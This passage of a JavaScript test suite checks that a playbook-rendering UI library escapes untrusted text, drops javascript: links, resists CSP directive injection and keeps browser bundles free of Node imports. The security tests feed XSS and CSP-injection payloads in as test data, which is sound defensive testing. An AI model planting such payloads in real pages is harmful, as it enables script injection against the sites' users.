  assert.equal(renderSiteResearchHtml(research).includes(expectedDefaultMeta), true);

  assert.equal(
    exportTeardownHtml(td, { cspImgSrc: "'self' data:" }).includes(expectedSelfMeta),
    true,
  );
  assert.equal(
    renderDashboardHtml(dash, { cspImgSrc: "'self' data:" }).includes(expectedSelfMeta),
    true,
  );
  assert.equal(
    renderSiteResearchHtml(research, { cspImgSrc: "'self' data:" }).includes(expectedSelfMeta),
    true,
  );

  // Directive injection attempt in cspImgSrc cannot break out into new CSP directives
  const injected = exportTeardownHtml(td, { cspImgSrc: "data:; script-src *" });
  assert.equal(injected.includes("script-src *"), false);
  assert.equal(injected.includes(expectedDefaultMeta), true);
});

test("browser entry dist/index.js is browser-safe with zero ssr or node:* imports", () => {
  const distDir = resolve(dirname(fileURLToPath(import.meta.url)), "../dist");
  const indexPath = resolve(distDir, "index.js");
  const indexSource = readFileSync(indexPath, "utf8");

  assert.equal(indexSource.includes("./ssr.js"), false);
  assert.equal(indexSource.includes("node:fs"), false);
  assert.equal("exportTeardownHtml" in browserEntry, false);
  assert.equal("renderTeardownToHtml" in browserEntry, false);

  // Recursively walk all local JS modules reachable from dist/index.js
  const visited = new Set();
  const stack = [indexPath];
  const specifierRe = /(?:from|import)\s+["']([^"']+)["']/g;

  while (stack.length > 0) {
    const file = stack.pop();
    if (visited.has(file)) continue;
    visited.add(file);
    const code = readFileSync(file, "utf8");
    for (const match of code.matchAll(specifierRe)) {
      const spec = match[1];
      assert.equal(spec.startsWith("node:"), false, `Unexpected Node import ${spec} in ${file}`);
      assert.notEqual(spec, "react-dom/server", `Unexpected react-dom/server import in ${file}`);
      assert.equal(spec.endsWith("/ssr.js") || spec === "./ssr.js", false, `Unexpected ssr import in ${file}`);
      if (spec.startsWith(".")) {
        stack.push(resolve(dirname(file), spec));
      }
    }
  }
  assert.ok(visited.size > 10, "should have traversed browser entry module graph");
});

test("rendered Markdown never leaks react-markdown node props onto DOM elements", () => {
  const td = {
    id: "md-props-1",
    site: "acme-tools.example",
    title: "Markdown Node Prop Check",
    chapters: [
      {
        key: "overview",
        title: "Formatting",
        sections: [
          {
            heading: "All Markdown Elements",
            body: [
              "# Heading 1",
              "## Heading 2",
              "### Heading 3",
              "#### Heading 4",
              "",
              "Paragraph with **bold**, *italic*, [external](https://safe.example/doc), and [anchor](#section-1).",
              "",
              "> Quoted insight with **emphasis**.",
              "",
              "- List item one",
              "- List item two",
              "",
              "| Metric | Value |",
              "| --- | ---: |",
              "| Visits | 1.45M |",
              "",
              "```js",
              "console.log('ok');",
              "```",
            ].join("\n"),
          },
        ],
      },
    ],
  };

  const html = renderTeardownToHtml(td);
  assert.equal(html.includes('node="[object Object]"'), false);
  assert.equal(/\snode=/.test(html), false);
  assert.match(html, /href="https:\/\/safe\.example\/doc"/);
  assert.match(html, /href="#section-1"/);
  assert.match(html, /mt-code-wrap/);
  assert.match(html, /<blockquote>/);
  assert.match(html, /<table>/);
});

function buildStructuredPlaybookContent(overrides = {}) {
  return {
    entry_kind: "tactic",
    knowledge_status: "active",
    evidence_level: "L3",
    tags: ["free_tools", "programmatic_seo"],
    conditions: {
      budget: "zero_budget",
      cadence: "one_off",
      team_size: "solo",
      time_to_results: "mid_term",
    },
    at_a_glance: {
      best_for: "Browser-local utilities with clear format pairs",
      skip_if: "Each page needs manual writing or heavy server GPUs",
    },
    why_it_works: [
      "Single-purpose browser tools answer the exact query, so visitors finish the job first and share it.",
    ],
    why_it_works_quotes: [
      {
        ref: "R1",
        text: "Visitors who finish a task directly in the browser return and share the page.",
      },
    ],
    flow: [
      { label: "Task query", sub: "Exact format pair" },
      { label: "Free utility", sub: "No login wall" },
      { label: "Result CTA", sub: "Contextual next step" },
    ],
    proof: [
      {
        subject: "fastpdf.example",
        host: "fastpdf.example",
        outcome: "positive",
        metric: "+34% sign-ups",
        takeaway: "Top 30 converter routes account for 74% of non-branded organic visits.",
        quotes: [
          {
            ref: "R1",
            text: "Top 30 converter routes account for 74% of non-branded organic visits.",
          },
        ],
        verified_at: "2026-12-02",
        data_sources: ["live_traffic_lookup", "site_research"],
      },
      {
        subject: "thinclone.example",
        host: "thinclone.example",
        outcome: "cautionary",
        metric: "-62% traffic after core update",
        takeaway: "Boilerplate swap pages without distinct presets lost rankings quickly.",
        quotes: [
          {
            ref: "R1",
            text: "Boilerplate swap pages without distinct presets lost rankings quickly.",
          },
        ],
      },
    ],
    comparison_table: {
      caption: "Completion rate by landing format",
      columns: ["Landing format", "Login wall", "Completion"],
      rows: [
        { cells: ["Gated tool", "Required", "12%"] },
        { cells: ["Browser-local tool", "None", "51%"] },
      ],
      quotes: [
        {
          ref: "R1",
          text: "Browser-local tools reached 51% completion versus 12% behind a login wall.",
        },
      ],
    },
    how_to: {
      prerequisites: "Keyword export for 30 long-tail utility pairs",
      steps: [
        {
          id: "s1",
          title: "Ship 20 high-intent routes",
          detail: "Put `<div data-tool></div>` above the fold and follow [the `noindex` guide](R1).",
          caution: "Swapping only the H1 across 200 URLs triggers index bloat.",
          examples: [
            {
              kind: "compare",
              label: "Page headline framing",
              bad: "Free Online File Converter Tool for Everyone",
              good: "Convert HEIC to PNG in Your Browser (No Upload)",
            },
            {
              kind: "snippet",
              label: "Minimal route metadata template",
              style: "code",
              text: "<title>Convert {from} to {to} Free in Browser</title>",
            },
          ],
        },
        {
          id: "s2",
          title: "Instrument first-use completion",
          detail: "Track completion rate and return visits per route.",
        },
      ],
    },
    sources: [
      {
        ref: "R1",
        title: "Converter Studio Growth Analysis",
        author: "Editorial Team",
        url: "https://safe-source.example/converter-analysis",
        publisher: "Growth Archive",
        evidence_level: "L3",
        origin: "observed_external",
        published_at: "2026-10-15",
        verified_at: "2026-12-01",
        note: "Domain already had 3-year age before scaling pages.",
      },
    ],
    conflicts: [
      {
        side_a: "Open tools lift activation.",
        side_b: "Gated tools lift recovery.",
        side_a_quotes: [{ ref: "R1", text: "Open tools lifted first-session activation." }],
        side_b_quotes: [{ ref: "R1", text: "Email-gated flows improved follow-up recovery." }],
        open_question: "Does a hybrid beat both?",
      },
    ],
    related: [{ id: "pb_free_tools_v1", why: "Upstream reference tactic forked for local testing." }],
    history: [
      { at: "2026-12-01", action: "NEW", summary: "Distilled structured tactic from case data." },
      { at: "2026-12-05", action: "REINFORCE", summary: "Added live traffic verification." },
    ],
    notes: "Monitor indexation weekly during the first month.",
    ...overrides,
  };
}

function buildClaimCheckContent(overrides = {}) {
  return {
    entry_kind: "claim_check",
    knowledge_status: "active",
    evidence_level: "L2",
    tags: ["analytics"],
    at_a_glance: { best_for: "Teams that report page views as growth" },
    claim_verdict: {
      statement: "More page views mean the product is growing.",
      verdict: "contradicted",
      reasoning: "Page views count loads, so one confused visitor can add ten.",
      exceptions: "Page views still help size ad inventory.",
    },
    proof: [
      {
        subject: "example-app.example",
        host: "example-app.example",
        outcome: "cautionary",
        metric: "Views +60%, sign-ups -4%",
        takeaway: "A redesign split one page into five.",
        quotes: [{ ref: "R1", text: "A redesign split one page into five." }],
      },
    ],
    sources: [buildStructuredPlaybookContent().sources[0]],
    ...overrides,
  };
}

const PLAYBOOK_SUMMARY = {
  id: "pb_sample_tools",
  slug: "free-tool-pages",
  title: "Single-Purpose Free Tool Pages",
  summary: "Capture high-intent non-branded search with fast browser-local utilities.",
  version: 2,
  source: "official",
  href: "/playbooks/free-tool-pages",
  entryKind: "tactic",
  knowledgeStatus: "active",
  evidenceLevel: "L3",
  tags: [
    { key: "free_tools", label: "Free tools", groupId: "acquisition" },
    { key: "programmatic_seo", label: "Programmatic SEO" },
  ],
  conditions: {
    budget: "zero_budget",
    cadence: "one_off",
    team_size: "solo",
    time_to_results: "mid_term",
  },
  risingSitesCount: 7,
  isSample: true,
  stepsCount: 2,
  examplesCount: 3,
  latestStats: null,
};

function renderPlaybook(props) {
  return renderToString(
    createElement(RendererProvider, null, createElement(PlaybookCardView, { mode: "detail", ...props })),
  );
}

/** Checks that each snippet appears after the previous one. */
function assertOrder(html, markers) {
  let last = -1;
  for (const marker of markers) {
    const at = html.indexOf(marker, last + 1);
    assert.ok(at > last, `${marker} must follow the previous block`);
    last = at;
  }
}

const visibleText = (html) => html.replace(/<[^>]+>/g, " ");

test("PlaybookCardView list rows show tags, conditions and counts, and flag only drafts and replaced entries", () => {
  const list = (overrides = {}) =>
    renderToString(
      createElement(
        RendererProvider,
        null,
        createElement(PlaybookCardView, { mode: "list", items: [{ ...PLAYBOOK_SUMMARY, ...overrides }] }),
      ),
    );
  const html = list();
  assert.match(html, /qw-pb-item-grid--no-stats/);
  assert.equal(html.includes("qw-pb-item-stats"), false, "null stats must omit the stats column");
  assert.match(html, /data-sample="true"[^>]*>Free sample/);
  assert.match(html, /data-rising-sites="7"[^>]*>7 rising sites/);
  // Tag pills expose their group so a host can theme them; tags without a group omit the attribute.
  assert.match(html, /data-tag="free_tools" data-tag-group="acquisition"[^>]*>Free tools/);
  assert.equal(/data-tag="programmatic_seo" data-tag-group/.test(html), false);
  assert.match(html, /Zero budget/);
  assert.match(html, /Mid-term/);
  assert.match(html, /2 steps/);
  assert.match(html, /3 real examples/);

  // Evidence grades and "contested" are for maintaining the library, not for readers.
  assert.doesNotMatch(visibleText(html), /Observed|Active/);
  assert.equal(list({ knowledgeStatus: "contested" }).includes("data-knowledge-status"), false);
  assert.match(list({ knowledgeStatus: "draft" }), /data-knowledge-status="draft"[^>]*>Draft/);
  assert.match(list({ knowledgeStatus: "superseded" }), /data-knowledge-status="superseded"[^>]*>Superseded/);
});

test("PlaybookCardView draws a tactic as overview, body and closing, with material kept inside its step", () => {
  const html = renderPlaybook({
    playbook: PLAYBOOK_SUMMARY,
    detail: {
      content: buildStructuredPlaybookContent(),
      examples: [],
      myNotes: [
        {
          playbook_id: "pb_sample_tools",
          playbook_scope: "official",
          project_id: "proj_pdfkit",
          project_name: "PDFKit",
          step_notes: [],
          first_test: {
            experiment: "Launch 5 focused converter routes for 14 days.",
            pass_signal: "300+ non-branded impressions and 15% tool completion rate.",
            kill_criteria: "Zero impressions after 28 days or bounce rate above 85%.",
          },
          runs: [
            {
              date: "2026-12-04",
              outcome: "positive",
              summary: "First 5 converter pages hit 420 impressions and 19% completion in week two.",
            },
          ],
          updated_at: "2026-12-05T00:00:00Z",
        },
      ],
    },
    backHref: "/playbooks",
    updatedAt: "2026-12-05",
    relatedHref: (id) => `/playbooks/${id}`,
    relatedPlaybook: (id) =>
      id === "pb_free_tools_v1"
        ? { title: "Free tools that rank", summary: "Answer the task first.", tags: [{ key: "free_tools", label: "Free tools" }] }
        : null,
    projectFitSlot: createElement("div", { "data-fit-card": "good_fit" }, "Good fit for your utility project"),
    headerActionsSlot: createElement("button", { type: "button", "data-export-btn": "yaml" }, "Export .yaml"),
  });

  assertOrder(html, [
    'class="qw-pb-top-line"',
    'class="qw-pb-overview"',
    "Single-Purpose Free Tool Pages</h1>",
    'class="qw-pb-lead"',
    'data-fact="best-for"',
    'data-fact="time"',
    'data-slot="project-fit"',
    'data-section-kind="my-runs"',
    'data-section-kind="why"',
    'data-section-kind="examples"',
    'data-section-kind="comparison"',
    'data-section-kind="conflicts"',
    'data-section-kind="how-to"',
    'data-section-kind="first-test"',
    'class="qw-pb-closing"',
    'data-section-kind="related"',
    'data-section-kind="sources"',
  ]);
  assert.match(html, /href="\/playbooks"/);
  assert.match(html, /data-export-btn="yaml"/);

  // Who it is not for and what it takes stay in the data, for assistants and the list filters.
  assert.doesNotMatch(html, /data-fact="(?:not-for|requirements)"/);
  assert.doesNotMatch(visibleText(html), /heavy server GPUs|Zero budget|1-2 weeks build/);
  assert.match(html, /data-fact="time"><dt>Time to results<\/dt><dd>2 weeks to 3 months<\/dd>/);
  assert.equal(visibleText(html).includes("Solo"), false);

  // The first step owns its caution and both pieces of material.
  const stepOne = html.slice(html.indexOf("Ship 20 high-intent routes"), html.indexOf("Instrument first-use completion"));
  assert.match(stepOne, /<strong>Note<\/strong>Swapping only the H1/);
  assert.match(stepOne, /data-example-kind="compare"[\s\S]*Better[\s\S]*Avoid/);
  assert.match(stepOne, /data-example-kind="snippet"[\s\S]*Copy[\s\S]*data-style="code"/);
  // Wording to copy comes without citation tags.
  assert.match(stepOne, /<dd>Convert HEIC to PNG in Your Browser \(No Upload\)<\/dd>/);
  // Backticks become code and [text](R1) links to the source.
  assert.match(stepOne, /<code class="qw-pb-code">&lt;div data-tool&gt;&lt;\/div&gt;<\/code>/);
  assert.match(
    stepOne,
    /<a[^>]*href="https:\/\/safe-source\.example\/converter-analysis"[^>]*>the <code class="qw-pb-code">noindex<\/code> guide/,
  );

  // Evidence rows name the site, open the source behind the row and lead with the number.
  const firstRow = html.slice(html.indexOf('data-proof-outcome="positive"'), html.indexOf('data-proof-outcome="cautionary"'));
  assert.match(firstRow, /href="https:\/\/safe-source\.example\/converter-analysis#:~:text=[^"]*"[\s\S]*fastpdf\.example[\s\S]*\+34% sign-ups/);
  assert.match(firstRow, /title="Converter Studio Growth Analysis"/);
  assert.match(
    firstRow,
    /data-proof-data-sources="live_traffic_lookup,site_research"[\s\S]*Additional data from Quiet Winners: Traffic checker, Site research \(Dec 2, 2026\)/,
  );
  const secondRow = html.slice(html.indexOf('data-proof-outcome="cautionary"'), html.indexOf('data-section-kind="comparison"'));
  assert.match(secondRow, /thinclone\.example/);
  assert.equal(secondRow.includes("data-proof-data-sources"), false);
  // Options to choose between sit under the table's own caption, not under "Real examples".
  assert.match(
    html,
    /data-section-kind="comparison"><h2 class="qw-pb-h2">Completion rate by landing format<\/h2>[\s\S]*Browser-local tool/,
  );
  assert.equal(html.includes("<caption>"), false);

  // Sources are listed in full without inline citation numbering.
  assert.match(html, /class="qw-pb-marked-list qw-pb-sources">/);
  assert.match(html, /Converter Studio Growth Analysis/);
  assert.match(html, /Editorial Team<\/span><span>Oct 15, 2026/);
  assert.equal(html.includes("qw-cite-pill"), false);
  assert.match(html, /href="\/playbooks\/pb_free_tools_v1"[^>]*>[\s\S]*Free tools that rank/);

  // Conflicting evidence now renders both sides and the open question visibly.
  assert.match(html, /data-section-kind="conflicts"[\s\S]*Open tools lift activation[\s\S]*Gated tools lift recovery[\s\S]*Does a hybrid beat both\?/);

  // Bookkeeping for assistants never reaches the reader.
  const text = visibleText(html);
  for (const hidden of [
    "Added live traffic verification",
    "Monitor indexation weekly",
    "Upstream reference tactic",
    "3-year age",
    "v2",
  ]) {
    assert.equal(text.includes(hidden), false, hidden);
  }
});

test("An evidence row opens the source it quotes or links, and stays plain text when there is nothing to open", () => {
  const source = (ref, url, title = ref) => ({
    ref,
    url,
    title,
    author: "Author",
    publisher: "Publisher",
    evidence_level: "L3",
    origin: "observed_external",
    published_at: "2026-10-01",
    verified_at: "2026-12-01",
  });
  const three = [
    source("R1", "https://one.example/post", "First post"),
    source("R2", "https://two.example/post", "Second post"),
    source("R3", null, "Interview"),
  ];
  /** The address and tooltip of the row's name, or null when the name is not a link. */
  const opens = (item, sources = three) => {
    const html = renderPlaybook({
      playbook: PLAYBOOK_SUMMARY,
      detail: {
        content: buildStructuredPlaybookContent({
          proof: [{ subject: "site.example", host: "site.example", outcome: "positive", ...item }],
          sources,
        }),
        examples: [],
      },
    });
    const start = html.indexOf('data-proof-outcome="positive"');
    const row = html.slice(start, html.indexOf("</li>", start));
    assert.match(row, /qw-pb-case-name[^>]*>site\.example</);
    const link = /<a\b[^>]*\bqw-pb-case-name\b[^>]*>/.exec(row)?.[0];
    return link ? [/href="([^"]*)"/.exec(link)?.[1], /title="([^"]*)"/.exec(link)?.[1]] : null;
  };
  const first = ["https://one.example/post", "First post"];
  const second = ["https://two.example/post", "Second post"];

  // Quote ref wins first (with text-fragment link), then [label](R#) link in prose, then sole source.
  assert.deepEqual(
    opens({
      takeaway: "Moved the form up.",
      quotes: [{ ref: "R2", text: "Form conversion rose 9%", from_image: true }],
    }),
    second,
  );
  assert.deepEqual(
    opens({
      takeaway: "Uses [this layout](R1) and reports the result.",
      quotes: [{ ref: "R2", text: "Conversions rose", from_image: true }],
    }),
    second,
  );
  assert.deepEqual(opens({ takeaway: "Uses [this layout](R1)." }), first);
  // A source without an address is passed over to the next quoted source with a URL.
  assert.deepEqual(
    opens({
      takeaway: "Said so twice.",
      quotes: [
        { ref: "R3", text: "From interview" },
        { ref: "R1", text: "From blog", from_image: true },
      ],
    }),
    first,
  );
  assert.equal(opens({ takeaway: "Said so in an interview.", quotes: [{ ref: "R3", text: "Audio clip" }] }), null);
  // With several sources an unlinked row cannot say which one it came from; with one it can.
  assert.equal(opens({ takeaway: "Moved the form up." }), null);
  assert.deepEqual(opens({ takeaway: "Moved the form up." }, [three[0]]), first);
  assert.equal(
    opens({ takeaway: "Uses [this](R1)." }, [source("R1", "javascript:alert(1)")]),
    null,
  );
  assert.equal(opens({ takeaway: "Uses [missing](R7)." }), null);
});

test("A step that is only a title draws no empty paragraph", () => {
  const html = renderPlaybook({
    playbook: PLAYBOOK_SUMMARY,
    detail: {
      content: buildStructuredPlaybookContent({
        how_to: { steps: [{ title: "List the tool in one directory" }, { title: "Check the link", detail: "Open the page source." }] },
      }),
      examples: [],
    },
  });
  const firstStep = html.slice(html.indexOf("List the tool in one directory"), html.indexOf("Check the link"));
  assert.ok(firstStep.length > 0);
  assert.equal(firstStep.includes("<p"), false);
  assert.match(html, /Open the page source\./);
});

test("PlaybookCardView pairs a belief with the facts on a claim check and leaves out anything to carry out", () => {
  const playbook = { ...PLAYBOOK_SUMMARY, entryKind: "claim_check", conditions: null };
  const html = renderPlaybook({ playbook, detail: { content: buildClaimCheckContent() } });
  assertOrder(html, [
    'data-fact="claim"><dt>Common myth</dt>',
    'data-fact="reality"><dt>What&#x27;s true</dt>',
    'data-section-kind="claim-evidence"',
    'data-section-kind="exceptions"',
    'data-section-kind="sources"',
  ]);
  // A bare verdict word would read as a judgment on the entry itself.
  assert.doesNotMatch(visibleText(html), /contradicted|Doesn&#x27;t hold up/i);

  // Only a contradicted belief is called a myth.
  const partly = renderPlaybook({
    playbook,
    detail: {
      content: buildClaimCheckContent({
        claim_verdict: { ...buildClaimCheckContent().claim_verdict, verdict: "partially_supported" },
      }),
    },
  });
  assert.match(partly, /data-fact="claim"><dt>Claim<\/dt>/);

  // Steps stored on a claim check are not drawn.
  const { how_to } = buildStructuredPlaybookContent();
  const withSteps = renderPlaybook({ playbook, detail: { content: buildClaimCheckContent({ how_to }) } });
  assert.equal(withSteps.includes('data-section-kind="how-to"'), false);
  assert.equal(withSteps.includes('data-section-kind="first-test"'), false);
});

test("PlaybookCardView shows a draft's raw note until the body is written", () => {
  const draft = {
    entry_kind: "tactic",
    knowledge_status: "draft",
    evidence_level: "L4",
    tags: [],
    why_it_works: [],
    proof: [],
    how_to: { steps: [] },
    sources: [],
    notes: "Ask returning readers to add the site.\n\n- Try the footer first",
  };
  const playbook = { ...PLAYBOOK_SUMMARY, knowledgeStatus: "draft", tags: [], conditions: null };
  const html = renderPlaybook({ playbook, detail: { content: draft } });
  assert.match(html, /data-knowledge-status="draft"[^>]*>Draft/);
  assert.match(html, /data-section-kind="note"[\s\S]*<li>Try the footer first<\/li>/);
  assert.equal(html.includes('data-section-kind="sources"'), false);
  assert.equal(html.includes("data-tag="), false);

  const written = renderPlaybook({
    playbook,
    detail: { content: { ...draft, why_it_works: ["Readers who add the site see it again."] } },
  });
  assert.equal(written.includes('data-section-kind="note"'), false);
});

test("PlaybookCardView marks replaced playbooks and links only related entries it can name", () => {
  const related = [
    { id: "pb_known", why: "Next step." },
    { id: "01a282b8-2a38-73b9-967b-799241604230", why: "Deleted entry." },
  ];
  const html = renderPlaybook({
    playbook: { ...PLAYBOOK_SUMMARY, knowledgeStatus: "superseded" },
    relatedHref: (id) => `/playbooks/${id}`,
    relatedPlaybook: (id) => (id.startsWith("pb_") ? { title: `Title of ${id}` } : null),
    detail: {
      content: buildStructuredPlaybookContent({
        knowledge_status: "superseded",
        superseded: {
          at: "2026-11-15",
          by: "pb_curated_ecosystems",
          reason: "Replaced by curated marketplace and integration directory playbook [R1].",
        },
        related,
      }),
    },
  });
  assert.match(html, /data-banner-kind="superseded"[\s\S]*Superseded playbook[\s\S]*Replaced by curated marketplace/);
  assert.match(html, /href="\/playbooks\/pb_curated_ecosystems"[^>]*>Title of pb_curated_ecosystems/);
  assert.match(html, /href="\/playbooks\/pb_known"[\s\S]*Title of pb_known/);
  assert.equal(html.includes("01a282b8"), false, "an id nobody can name must not be shown");

  const unresolved = renderPlaybook({
    playbook: PLAYBOOK_SUMMARY,
    relatedHref: (id) => `/playbooks/${id}`,
    detail: { content: buildStructuredPlaybookContent({ related }) },
  });
  assert.equal(unresolved.includes('data-section-kind="related"'), false);
});

test("PlaybookCardView escapes untrusted text, drops unsafe links, and keeps its styles and wording clean", () => {
  const xss = '<script>alert("xss")</script><img src=x onerror=alert(1)>';
  const content = buildStructuredPlaybookContent({
    knowledge_status: "superseded",
    why_it_works: [`Mechanism ${xss} [R1]`],
    proof: [{ subject: `evil.example ${xss}`, host: "evil.example", outcome: "mixed", metric: xss, takeaway: xss }],
    how_to: {
      steps: [
        {
          title: xss,
          detail: `${xss} and \`${xss}\` and [${"click"}](R1)`,
          caution: xss,
          examples: [{ kind: "snippet", label: xss, text: xss, style: "code" }],
        },
      ],
    },
    sources: [
      {
        ref: "R1",
        title: `Untrusted Source ${xss}`,
        author: xss,
        url: "javascript:alert(5)",
        publisher: xss,
        evidence_level: "L4",
        origin: "author_claim",
        published_at: null,
        date_note: xss,
        verified_at: "2026-12-01",
        excerpt: `Excerpt ${xss}`,
        note: xss,
      },
      {
        ref: "R2",
        title: "Safe Source",
        author: "Author",
        url: "https://trusted.example/article",
        publisher: "Trusted",
        evidence_level: "L2",
        origin: "controlled_test",
        published_at: "2026-11-01",
        verified_at: "2026-12-01",
      },
    ],
    superseded: { at: "2026-12-01", by: "pb_next", reason: xss },
    related: [{ id: "pb_next", why: xss }],
  });
  const html = renderPlaybook({
    playbook: {
      id: "pb_xss",
      slug: "pb-xss",
      title: `Safe Title ${xss}`,
      summary: `Summary ${xss}`,
      source: "local",
      knowledgeStatus: "superseded",
    },
    backHref: "javascript:alert(1)",
    relatedHref: () => "javascript:alert(9)",
    relatedPlaybook: () => ({ title: xss, summary: xss }),
    detail: {
      content,
      examples: [{ period: "2026-12", host: "unsafe-link.example", href: "javascript:alert(2)", role: "benchmark", summary: xss }],
    },
  });
  assert.equal(html.includes("<script"), false);
  assert.equal(html.includes("<img src=x"), false);
  assert.equal(/<[^>]*\bonerror\s*=/i.test(html), false);
  assert.equal(/href="(?:javascript|data|vbscript):/.test(html), false);
  assert.equal(html.includes("qw-pb-back-link"), false, "unsafe backHref must be omitted");
  assert.match(html, /href="https:\/\/trusted\.example\/article"/);

  const wsCss = getWorkspaceCss();
  assert.equal(/:root\b/.test(wsCss), false);
  assert.equal(/\.(?:mt|rq)-[a-z0-9_-]+/i.test(wsCss), false);
  assert.match(wsCss, /\.qw-ui \.qw-pb-my-note \.qw-pb-text\s*\{[^}]*white-space:\s*pre-line/);
  assert.match(wsCss, /\.qw-ui \.qw-pb-runs \.qw-pb-text\s*\{[^}]*white-space:\s*pre-line/);
  assert.match(wsCss, /\.qw-ui \.qw-pb-run-source-note\s*\{[^}]*white-space:\s*pre-line/);
  for (const [key, val] of Object.entries(DEFAULT_MESSAGES)) {
    if (!key.startsWith("workspace.playbooks.")) continue;
    assert.equal(val.includes("\u2014"), false, `Playbook message "${key}" must not contain em-dash`);
  }
});

test("PlaybookCardView renders hand-edited content with missing or malformed parts", () => {
  const html = renderPlaybook({
    playbook: {
      id: "pb_partial",
      slug: "pb-partial",
      title: "Hand-Edited Partial Playbook",
      summary: "Loaded from audit drawer before validation fixes.",
      source: "local",
    },
    detail: {
      content: {
        entry_kind: "tactic",
        knowledge_status: "draft",
        evidence_level: "L4",
        tags: [],
        at_a_glance: { best_for: 7, skip_if: null },
        why_it_works: ["Partial note without full nested arrays.", { bad: 1 }],
        proof: [{ subject: "partial.example", outcome: "mixed", takeaway: "Partial proof entry." }, "not-an-object"],
        comparison_table: { columns: "bad", rows: 3 },
        how_to: {
          prerequisites: undefined,
          steps: [{ title: "Rough draft step", detail: undefined, examples: [{ kind: "compare", bad: 123 }, "x"] }],
        },
        sources: [
          { title: "Source without a ref", url: null },
          {
            ref: "R1",
            title: "Internal Run Log",
            author: "Owner",
            url: null,
            locator: "Project Alpha Q4 log",
            published_at: null,
          },
        ],
        conflicts: undefined,
        related: undefined,
        history: [{ summary: "Manual edit without date or action." }],
      },
    },
  });
  assert.match(html, /Hand-Edited Partial Playbook/);
  assert.match(html, /Partial note without full nested arrays/);
  assert.match(html, /partial\.example/);
  assert.match(html, /Rough draft step/);
  assert.equal(html.includes('data-section-kind="first-test"'), false);
  assert.equal(html.includes('data-section-kind="comparison-table"'), false);
  // An offline source says where to find it.
  assert.match(html, /Internal Run Log[\s\S]*Owner<\/span><span>Project Alpha Q4 log/);
  assert.equal(html.includes("[object Object]"), false);
});

test("shared citationLayout pure helpers compute phrase lead trim, row fit, excerpt clipping, and margin piles", () => {
  // Phrase lead trimming skips trailing punctuation & spaces from a preceding citation
  assert.equal(citeLeadLength(". Next sentence"), 2);
  assert.equal(citeLeadLength("  Alpha"), 2);
  assert.equal(citeLeadLength("Already clean"), 0);

  // coverRestArea accounts for brief height, expanded reserve, and overflow tolerance
  assert.deepEqual(coverRestArea({ brief: 200, reserve: 282, row: 35, gap: 6 }), {
    area: 282,
    tolerance: 0,
  });
  assert.deepEqual(coverRestArea({ brief: 300, reserve: 282, row: 35, gap: 6 }), {
    area: 300,
    tolerance: 41,
  });

  // fitRows keeps all rows when they fit inside the measured budget
  const allFit = fitRows({
    heights: [35, 35, 35],
    gap: 6,
    fold: 34,
    area: 140,
    current: null,
  });
  assert.deepEqual(allFit.visible, [0, 1, 2]);
  assert.equal(allFit.hidden, 0);
  assert.equal(allFit.budget, null);

  // fitRows keeps the active expanded row visible and folds overflow rows into the fold button
  const folded = fitRows({
    heights: [35, 35, 35, 35],
    gap: 6,
    fold: 34,
    area: 170,
    current: { index: 2, height: 120 },
  });
  assert.ok(folded.visible.includes(2), "active expanded row must remain visible");
  assert.ok(folded.hidden > 0, "overflow rows should fold cleanly");

  // excerptClip stops at the last full line fitting within the remaining card budget
  assert.equal(excerptClip([20, 40, 60, 80], 100, 150), 40);
  assert.equal(excerptClip([20, 40], 100, 110), 0);

  // marginPiles joins adjacent groups when the next block's anchor lands inside the previous group's reserve
  const piles = marginPiles({
    anchors: [0, 60, 320],
    contents: [35, 35, 35],
    reserves: [116, 116, 116],
    gaps: [0, 12, 12],
  });
  assert.deepEqual(piles.joined, [true, false, false]);
});

test("PlaybookCardView renders proof year and origin, caveats, text-fragment quote links, collapsed quotes, conflicts, and my_notes across all 7 locales", () => {
  const v3Content = {
    entry_kind: "tactic",
    knowledge_status: "contested",
    evidence_level: "L2",
    tags: ["pricing_page", "conversion"],
    conditions: {
      budget: "zero_budget",
      cadence: "one_off",
      team_size: "solo",
      time_to_results: "short_term",
    },
    at_a_glance: {
      best_for: "Paid guides and SaaS tiers with 2 to 4 plans",
      skip_if: "Single flat-price products with no comparison needed",
    },
    why_it_works: ["Clear side-by-side plan comparisons reduce choice hesitation."],
    why_it_works_quotes: [
      {
        ref: "R1",
        text: "Readers converted faster once all three bundles sat in one side-by-side comparison grid.",
      },
    ],
    proof: [
      {
        subject: "LeafNote Health",
        host: "leafnote.example",
        outcome: "positive",
        metric: "Conversions +28%",
        when: "2018-01",
        caveat: "None of the three product cards displayed a price on the comparison page.",
        takeaway: "Adding a three-product comparison table lifted guide purchases by 28%.",
        quotes: [
          {
            ref: "R1",
            text: "Adding a clear comparison table lifted purchases by 28% during the two-week A/B test across all three guides.",
          },
        ],
      },
      {
        subject: "PhotoChart App",
        host: "photochart.example",
        outcome: "mixed",
        metric: "Chart CTR +9%",
        takeaway: "Screenshot chart showed a modest lift in checkout clicks.",
        quotes: [
          {
            ref: "R2",
            text: "Checkout CTA click-through rose from 4.1% to 4.5%.",
            from_image: true,
          },
        ],
      },
      {
        subject: "Founder Interview",
        outcome: "reference",
        when: "2024 Q3",
        takeaway: "Reported simpler checkout copy in a podcast.",
        quotes: [
          {
            ref: "R3",
            text: "We removed two tiers and support tickets dropped.",
          },
        ],
      },
      {
        subject: "MarketPulse Tracker",
        host: "marketpulse.example",
        outcome: "positive",
        when: "2023-07-19",
        takeaway: "Observed higher plan click-through after compacting plan rows.",
        quotes: [
          {
            ref: "R4",
            text: "Plan selection clicks increased once rows fit above the fold.",
          },
        ],
      },
    ],
    comparison_table: {
      caption: "Plan count vs conversion lift",
      columns: ["Layout", "Observed change"],
      rows: [
        { cells: ["3-tier grid", "+28%"] },
        { cells: ["5-tier grid", "-6%"] },
      ],
      quotes: [{ ref: "R1", text: "Three tiers outperformed five tiers on mobile and desktop." }],
    },
    how_to: {
      prerequisites: "Analytics event on checkout start",
      steps: [
        {
          id: "s1",
          title: "Group features into 3 scannable rows",
          detail: "Keep each row tied to one concrete outcome.",
        },
        {
          id: "s2",
          title: "Highlight one recommended plan",
          detail: "Mark the plan most buyers choose.",
        },
      ],
    },
    sources: [
      {
        ref: "R1",
        title: "LeafNote Pricing Grid Split Test",
        author: "Research Team",
        publisher: "Growth Case Archive",
        url: "https://cases.example/leafnote-pricing",
        evidence_level: "L2",
        origin: "controlled_test",
        published_at: "2020-05-12",
        verified_at: "2026-12-20",
      },
      {
        ref: "R2",
        title: "Founder Thread on Pricing",
        author: "Jane Builder",
        publisher: "Founder Notes",
        url: "https://notes.example/thread#chart",
        evidence_level: "L4",
        origin: "author_claim",
        published_at: "2025-03-01",
        verified_at: "2026-12-20",
      },
      {
        ref: "R3",
